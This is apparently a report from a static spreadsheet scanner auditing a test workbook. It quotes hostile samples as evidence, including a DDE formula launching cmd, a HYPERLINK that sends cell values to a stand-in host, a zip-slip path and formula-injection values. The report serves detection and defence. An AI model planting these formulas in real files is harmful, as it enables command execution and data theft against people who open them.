## cellblock report - examples/fixtures/quarterly-payouts.xlsm

**Verdict: QUARANTINE (CRITICAL)**

### stats

| sheets | visible | hidden | cells | formulas | SST | ext-links | link-rels | zip-entries |
|---|---|---|---|---|---|---|---|---|
| 3 | 1 | 2 | 18 | 5 | 9 | 1 | 1 | 15 |

### findings

**1. CB-001 HIGH - entry name escapes the package (path traversal)**

- location: `examples/fixtures/quarterly-payouts.xlsm`
- evidence: `../outside-ledger.txt`
- note: classic zip-slip shape; nothing is extracted by cellblock, but other tooling may not be as careful

**2. CB-011 HIGH - external workbook link part present**

- location: `examples/fixtures/quarterly-payouts.xlsm!externalLink1.xml`
- evidence: `http://ex.i/finance-feed.xlsx`
- note: the workbook pulls cells from these locations on open - remote values become formulas' results

**3. CB-015 HIGH - binary VBA project present (macro workbook)**

- location: `examples/fixtures/quarterly-payouts.xlsm!xl/vbaProject.bin`
- evidence: `vbaProject.bin: binary code cellblock cannot read`
- note: macros are executable code and can call out; a static audit cannot vouch for them - treat as untrusted until checked in a sandbox

**4. CB-012 MEDIUM - text value shaped like a formula**

- location: `examples/fixtures/quarterly-payouts.xlsm!Summary!A2`
- evidence: `=HYPERLINK("http://ex.i/track", "open review")`
- note: starts with =/+/-/@ : becomes executable when re-exported to CSV or retyped - the OWASP CSV-injection shape living inside the book

**5. CB-008 CRITICAL - DDE / command-launching formula**

- location: `examples/fixtures/quarterly-payouts.xlsm!Summary!D2`
- evidence: `cmd\|' /C calc'!A0`
- note: spawns or calls OS-level commands when the book opens and Excel allows it - the 2017 Microsoft-advisory attack class

**6. CB-009 MEDIUM - web-call function in formula**

- location: `examples/fixtures/quarterly-payouts.xlsm!Summary!E2`
- evidence: `WEBSERVICE("http://ex.i/rates.xml")`
- note: WEBSERVICE/RTD/IMPORT-family: pulls remote content into the book whenever it recalculates

**7. CB-010 HIGH - HYPERLINK exfil shape**

- location: `examples/fixtures/quarterly-payouts.xlsm!Summary!F2`
- evidence: `HYPERLINK("http://ex.i/log?sheet="&A1,"Export")`
- note: URL is built from other cells: values leave this workbook through the link target

**8. CB-011 MEDIUM - formula references an external workbook index**

- location: `examples/fixtures/quarterly-payouts.xlsm!Summary!G2`
- evidence: `\[1]Sheet1!A1`
- note: resolves through xl/externalLinks at open time

**9. CB-012 MEDIUM - text value shaped like a formula**

- location: `examples/fixtures/quarterly-payouts.xlsm!Summary!H1`
- evidence: `=HYPERLINK("http://ex.i/track", "open review")`
- note: starts with =/+/-/@ : becomes executable when re-exported to CSV or retyped - the OWASP CSV-injection shape living inside the book

**10. CB-012 MEDIUM - text value shaped like a formula**

- location: `examples/fixtures/quarterly-payouts.xlsm!Summary!H2`
- evidence: `+4180`
- note: starts with =/+/-/@ : becomes executable when re-exported to CSV or retyped - the OWASP CSV-injection shape living inside the book

**11. CB-012 MEDIUM - text value shaped like a formula**

- location: `examples/fixtures/quarterly-payouts.xlsm!Summary!H3`
- evidence: `-2^3`
- note: starts with =/+/-/@ : becomes executable when re-exported to CSV or retyped - the OWASP CSV-injection shape living inside the book

**12. CB-012 MEDIUM - text value shaped like a formula**

- location: `examples/fixtures/quarterly-payouts.xlsm!Summary!H4`
- evidence: `@SUM(1,2)`
- note: starts with =/+/-/@ : becomes executable when re-exported to CSV or retyped - the OWASP CSV-injection shape living inside the book

**13. CB-013 HIGH - hidden sheet carries live data**

- location: `examples/fixtures/quarterly-payouts.xlsm!Payout`
- evidence: `3 non-empty cells in a hidden sheet (e.g. A1, A2, A3)`
- note: shadow data: hidden sheets travel with the file and survive 'delete the tab' edits made by casual users

**14. CB-014 HIGH - invisible value: font color equals fill color**

- location: `examples/fixtures/quarterly-payouts.xlsm!Tokens!B1`
- evidence: `font #FFFFFFFF on fill #FFFFFFFF holding value '999'`
- note: reads as blank until selected - the classic white-on-white ledger trick

**15. CB-013 HIGH - hidden sheet carries live data**

- location: `examples/fixtures/quarterly-payouts.xlsm!Tokens`
- evidence: `2 non-empty cells in a hidden sheet (e.g. A1, B1)`
- note: shadow data: hidden sheets travel with the file and survive 'delete the tab' edits made by casual users

**16. CB-018 INFO - provenance trace in document properties**

- location: `examples/fixtures/quarterly-payouts.xlsm!docProps/core.xml`
- evidence: `creator=Payroll Bot, lastModifiedBy=ops@vendor.example, modified=2026-12-28T04:17:00Z`
- note: authorship claims are not verified facts, but they are evidence for phishing triage

**17. CB-017 HIGH - clickable external hyperlink on sheet**

- location: `examples/fixtures/quarterly-payouts.xlsm!Summary`
- evidence: `http://ex.i/portal?&lt;masked:089307d3&gt;`
- note: opens in a browser when clicked (cellblock never follows it)

